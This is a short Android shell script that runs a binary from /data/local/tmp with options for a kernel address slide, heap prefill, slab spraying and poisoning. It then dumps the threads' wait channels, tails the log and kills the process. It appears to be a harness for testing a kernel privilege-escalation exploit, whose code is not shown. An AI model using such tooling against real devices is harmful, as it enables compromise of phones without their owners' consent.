#!/system/bin/sh
cd /data/local/tmp
./t98260 --slide 0x2738880000 --target bootid --prefill 14000 \
    --pushers 90 --msf-pre 200 --msf-slabs 10 --msf-stages 4 --msf-stage-ms 20 \
    --spray 400 --poisonall --rounds 1 > /data/local/tmp/h.log 2>&1 &
TPID=$!
sleep 7
echo "--- main task wchan: $(cat /proc/$TPID/wchan 2>/dev/null)"
echo "--- threads:"
for t in /proc/$TPID/task/*; do
  echo "  $(basename $t) $(cat $t/wchan 2>/dev/null) $(awk '/^State/{print $2}' $t/status 2>/dev/null)"
done
echo "--- log tail"
tail -3 /data/local/tmp/h.log
kill -9 $TPID 2>/dev/null
echo done
